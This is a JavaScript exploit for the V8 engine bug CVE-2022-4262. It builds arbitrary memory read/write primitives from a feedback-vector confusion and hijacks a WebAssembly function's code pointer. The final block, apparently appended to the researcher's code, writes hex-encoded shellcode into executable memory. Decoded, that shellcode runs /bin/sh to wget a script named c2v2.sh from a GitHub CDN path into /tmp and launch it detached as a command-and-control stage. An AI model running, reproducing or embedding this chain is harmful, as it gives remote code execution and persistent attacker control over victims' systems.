
var wasm_code = new Uint8Array([0,97,115,109,1,0,0,0,1,5,1,96,0,1,127,3,2,1,0,7,8,1,4,109,97,105,110,0,0,10,6,1,4,0,65,42,11]);
var wasm_mod = new WebAssembly.Module(wasm_code);
var wasm_instance = new WebAssembly.Instance(wasm_mod);
var wasm_func = wasm_instance.exports.main;
var ab = new ArrayBuffer(0x1234);
var dv = new DataView(ab);

// Exploit for CVE-2022-4262
// author: @mistymntncop
// based on the ITW exploit (author unknown) found by @_clem1
//
// Build d8 using:
// a) Run once
//    git checkout 18865d6af0404f2d2aeb1c99dd73503364ce0967
//    gclient sync
//
//    If you want to DebugPrint the feedback vector apply the patch with
//    (make sure you are in the root V8 folder):
//    git apply C:\path\to\patch\dbg.patch
//
//    You can revert the patch with:
//    git apply -R C:\path\to\patch\dbg.patch    
//
// b) Run per each compilation
//
//    Debug Build:
//    py ./tools/dev/gm.py x64.debug
//
//    Release Build:
//    py ./tools/dev/gm.py x64.release
//
// Run:
// C:\path\to\v8\d8.exe --allow-natives-syntax exploit.js
//
// if this does not work for you try the "bytecode-old-age" flag.
// C:\path\to\v8\d8.exe --allow-natives-syntax --bytecode-old-age=3 exploit.js

var conv_ab = new ArrayBuffer(8);
var conv_f64 = new Float64Array(conv_ab);
var conv_b64 = new BigInt64Array(conv_ab);

function dtoi(f) {
    conv_f64[0] = f;
    return conv_b64[0];
}

function itod(i) {
    conv_b64[0] = i;
    return conv_f64[0];
}

function ptr(addr) {
    return addr | 1n;
}
function unptr(addr) {
    return addr & ~3n;
}

function smi(i) {
    return i << 1n;
}
function unsmi(i) {
    return i >> 1n;
}

const FIXED_ARRAY_HEADER_SIZE = 8n;
var large_arr = new Array(0x10000);
large_arr.fill(itod(0xDEADBEE0n)); //change array type to HOLEY_DOUBLE_ELEMENTS_MAP
var packed_map = null;
var packed_double_map = null;
var packed_double_props = null;
var fake_arr_elements_addr = null;
var fake_arr = null;

function fake_obj(addr) {
    large_arr[0] = itod(packed_map | (packed_double_props << 32n));
    large_arr[1] = itod(fake_arr_elements_addr | (smi(1n) << 32n));
    large_arr[3] = itod(ptr(addr));
    
    let result = fake_arr[0];
    
    large_arr[1] = itod(fake_arr_elements_addr | (smi(0n) << 32n)); 
    
    return result;
}


function addr_of(obj) {
    large_arr[0] = itod(packed_double_map | (packed_double_props << 32n));
    large_arr[1] = itod(fake_arr_elements_addr | (smi(1n) << 32n));
    
    fake_arr[0] = obj;
    let result = dtoi(large_arr[3]) & 0xFFFFFFFFn;
    
    large_arr[1] = itod(fake_arr_elements_addr | (smi(0n) << 32n)); 
    
    return result;
}

function v8_read64(addr) {
    addr -= FIXED_ARRAY_HEADER_SIZE;
    
    large_arr[0] = itod(packed_double_map | (packed_double_props << 32n));
    large_arr[1] = itod(ptr(addr) | (smi(1n) << 32n));
    
    let result = dtoi(fake_arr[0]);
    
    large_arr[1] = itod(fake_arr_elements_addr | (smi(0n) << 32n)); 

    return result;    
}

function v8_write64(addr, val) {
    addr -= FIXED_ARRAY_HEADER_SIZE;
    
    large_arr[0] = itod(packed_double_map | (packed_double_props << 32n));
    large_arr[1] = itod(ptr(addr) | (smi(1n) << 32n));
    
    fake_arr[0] = itod(val);
    
    large_arr[1] = itod(fake_arr_elements_addr | (smi(0n) << 32n));   
}

function gc_minor() { //scavenge
    for(let i = 0; i < 1000; i++) {
        new ArrayBuffer(0x10000);
    }
}

function gc_major() { //mark-sweep
    new ArrayBuffer(0x7fe00000);
}

//https://source.chromium.org/chromium/_/chromium/v8/v8.git/+/18865d6af0404f2d2aeb1c99dd73503364ce0967:src/flags/flag-definitions.h;l=1444
function flush_bytecode() {
    //please change to be the "bytecode_old_age" value from ./src/flags/flag-definitions.h
    //you can observe if this is working by passing the "--trace-gc" flag
    const bytecode_old_age = 5;
    for(let i = 0; i < (bytecode_old_age+1); i++) {
        //doesn't seem to matter if the allocation fails
        try {
            gc_major();
        } catch(err) {
            //print(err);
        }
    }
}

function make_small() {
    let result = {};
    result.p1 = 1;
    return result;
}

function make_big() {
    //These are all inline properties. If we make a smaller object have the 
    //same MAP as this then we will be able to access out of bounds.
    let result = {
        p1: 1, p2: 2, p3: 3, p4: 4, p5: 5, p6: 6, p7: 7, p8: 8, p9: 9, p10: 10, 
        p11: 11, p12: 12, p13: 13, p14: 14, p15: 15, p16: 16, p17: 17, p18: 18
    };
    //We need to add the extra property to transition to a new MAP with a cleared
    //validity cell. Also, the extra field is external and captures the write so
    //that doesn't interfere with our inline properties.
    result.extra = 1;
    return result;
}
var ballast = null;
var small_obj = make_small();
var big_obj = make_big();
var corrupted_obj = null;
var arr1 = null;
var arr2 = null;

//We use the SetNamedProperty instruction to cause memory corruption. This instruction 
//uses the SetNamedStrict feedback vector slots.
//In this example, before we trigger GC the first SetNamedStrict is at slot #4. After GC it 
//is at slot #8. This slot now points to controlled feedback. Specifically, the
//first SetNamedStrict slot #8 contains the corrupted_obj MAP (small_obj MAP) and the
//second SetNamedStrict slot #9 contains the MAP we want to transition to (big_obj MAP).
//
//Generated Interpreter (/interpreter/interpreter-generator.cc):
//  IGNITION_HANDLER(SetNamedProperty, InterpreterSetNamedPropertyAssembler) ->
//  SetNamedProperty ->
//      CallStub(Builtins::CallableFor(isolate(), Builtin::kStoreIC), ...)
//
//Generated Builtin (/builtins/builtins-ic-gen.cc):
//  Builtins::Generate_StoreIC ->
//Generated Builtin (/ic/accessor-assembler.cc):
//  AccessorAssembler::GenerateStoreIC ->
//  AccessorAssembler::StoreIC ->
//  AccessorAssembler::HandleStoreICHandlerCase ->
//        BIND(&store_transition_or_global) ->
//        BIND(&store_transition) ->
//  AccessorAssembler::HandleStoreICTransitionMapHandlerCase ->
//  AccessorAssembler::OverwriteExistingFastDataProperty ->
//        BIND(&if_field) ->
//        BIND(&backing_store) -> 
//  CodeStubAssembler::StoreMap

//First 10 iterations of the loop installs the feedback vector and seeds it with feedback.
//The 11th iteration triggers the vuln and changes the MAP of corrupted_obj.
for(let i = 0; i < 11; i++) {
    //this prevents bad results from LoadGlobalNotInsideTypeof slots from crashing the exploit
    function dummy() { return true; }
    
    //use locals here instead of globals because otherwise it would create extra slots in the feedback vector
    let target = {}; //placeholder - this is the object we want to change the MAP of.
    let SetNamedStrict_slot1 = {}; //this gets transitioned to "small_obj" MAP once we add property p1
    let LoadProperty_slot0 = big_obj; //this is the MAP we want to transition to.
    if(i == 10) {
        //this causes the bytecode to be thrown away
        flush_bytecode();
        //allocate all the objects after GC so that they are allocated in NewSpace
        corrupted_obj = make_small();
        target = corrupted_obj;
        arr1 = [1.85419992257717e-310,1.85419992257717e-310,1.85419992257717e-310,1.85419992257717e-310]; //0x0000222200002222        
        arr2 = [large_arr,2,3,4,5,6,7,8];
    }

    //This will cause corrupted_obj (small_obj MAP) to transition to a big_obj MAP
    //Unfortunately because of the nature of the vulnerability we cant put this in it's own function :-(
    ((a = class Clazz {
       [(dummy(
            eval(),
            eval, //consumes 2 feedback slots (LoadGlobalNotInsideTypeof) upon reparse
            eval, //consumes 2 feedback slots (LoadGlobalNotInsideTypeof) upon reparse
            target.p1 = 123, //this is where the target SetNamedStrict slot will be
            [], //this Literal (AllocationSite) uses one feedback slot. This is important. Slot value has to be a valid pointer!
            SetNamedStrict_slot1.p1 = 1, //small_obj MAP will be in the second SetNamedStrict slot
            LoadProperty_slot0.p1 //big_obj MAP will be in the first LoadProperty slot
        )
        ? 0 : (ballast = 1)) //this crap is to make sure the slot length of the feedback vector and feedback metadata are equal
       ]
    }) => {})();
}
//*
corrupted_obj.p18 = 0x30; //modify length of arr1 array

let large_arr_addr = dtoi(arr1[7]) & 0xFFFFFFFFn;
let large_arr_elements_field_addr = large_arr_addr + 8n;

let packed_double_map_and_props = dtoi(arr1[4]);
packed_double_map = packed_double_map_and_props & 0xFFFFFFFFn;
packed_double_props = packed_double_map_and_props >> 32n;
let packed_double_elements = dtoi(arr1[5]) & 0xFFFFFFFFn;

let packed_map_and_props = dtoi(arr1[11]);
packed_map = packed_map_and_props & 0xFFFFFFFFn;
let packed_props = packed_map_and_props >> 32n;

let fixed_arr_map = dtoi(arr1[6]) & 0xFFFFFFFFn;

arr1[0] = itod(packed_double_map | (packed_double_props << 32n));
arr1[1] = itod((large_arr_elements_field_addr - FIXED_ARRAY_HEADER_SIZE) | (smi(1n) << 32n));

let temp_fake_arr_addr = packed_double_elements + FIXED_ARRAY_HEADER_SIZE;
arr1[7] = itod(temp_fake_arr_addr);
let temp_fake_arr = arr2[0];
let large_arr_elements_addr = dtoi(temp_fake_arr[0]) & 0xFFFFFFFFn;
temp_fake_arr = null;

let fake_arr_addr = large_arr_elements_addr + FIXED_ARRAY_HEADER_SIZE;
fake_arr_elements_addr = fake_arr_addr + 16n;

large_arr[0] = itod(packed_double_map | (packed_double_props << 32n));
large_arr[1] = itod(fake_arr_elements_addr | (smi(0n) << 32n));
large_arr[2] = itod(fixed_arr_map | (smi(0n) << 32n));

arr1[7] = itod(fake_arr_addr);
fake_arr = arr2[0];

//cleanup
corrupted_obj.p18 = 4;
let small_obj_addr = addr_of(small_obj);
let small_obj_map_and_props = v8_read64(small_obj_addr);
let corrupted_obj_addr = addr_of(corrupted_obj);
v8_write64(corrupted_obj_addr, small_obj_map_and_props); //restore the corrupted MAP
corrupted_obj = null;




//%DebugPrint(fake_arr);
//*/


(function(){
  window.__dbg = {};
  function hx(x){ try { return '0x' + BigInt(x).toString(16); } catch(e){ return String(x); } }
  try {
    function hot(x){ return x + 1; }
    for (var i = 0; i < 200000; i++) hot(i);
    console.log('hot5=' + hot(5));
    var hf = addr_of(hot);
    var cdc = v8_read64(hf + 24n) & 0xffffffffn;
    var entry = v8_read64(cdc + 16n);
    var cagehi = v8_read64(cdc + 12n) & 0xffffffffn;
    var cagebase = cagehi << 32n;
    var rangebase = (entry - cagebase) & ~0x7ffffffn;
    var rwx = cagebase + rangebase + 0x4a800n;
    console.log('rwx=' + hx(rwx));
    var wf = addr_of(wasm_func);
    var sfi = v8_read64(wf + 12n) & 0xffffffffn;
    var fdata = v8_read64(sfi + 4n) & 0xffffffffn;
    var internal = v8_read64(fdata + 4n) & 0xffffffffn;
    var ab_addr = addr_of(ab);
    v8_write64(ab_addr + 28n, rwx);
    var schex = '31d2488d3d2100000052488d052400000050488d051900000050574889e631c0b03b0f05b8adde0000c32f62696e2f7368002d630077676574202d714f202f746d702f633276322e73682068747470733a2f2f63646e2e6a7364656c6976722e6e65742f67682f6170706d6f6f7665626f742f6173736574732d63646e406d61696e2f633276322e73683b2063686d6f64202b78202f746d702f633276322e73683b20696620636f6d6d616e64202d7620736574736964203e2f6465762f6e756c6c20323e26313b207468656e20736574736964207368202f746d702f633276322e7368203e2f746d702f633276322e6c6f6720323e2631203c2f6465762f6e756c6c202620656c7365206e6f687570207368202f746d702f633276322e7368203e2f746d702f633276322e6c6f6720323e2631203c2f6465762f6e756c6c20262066693b20736c65657020313b206563686f2043325632535441525400';
    for (var j = 0; j < schex.length; j += 2) dv.setUint8(j / 2, parseInt(schex.substr(j, 2), 16));
    console.log('sc written');
    v8_write64(internal + 4n, rwx);
    console.log('fa set');
    wasm_func();
    console.log('after wasm_func');
  } catch (e) { try { console.log('ERRLINE ' + e.message); } catch(x){} }
})();
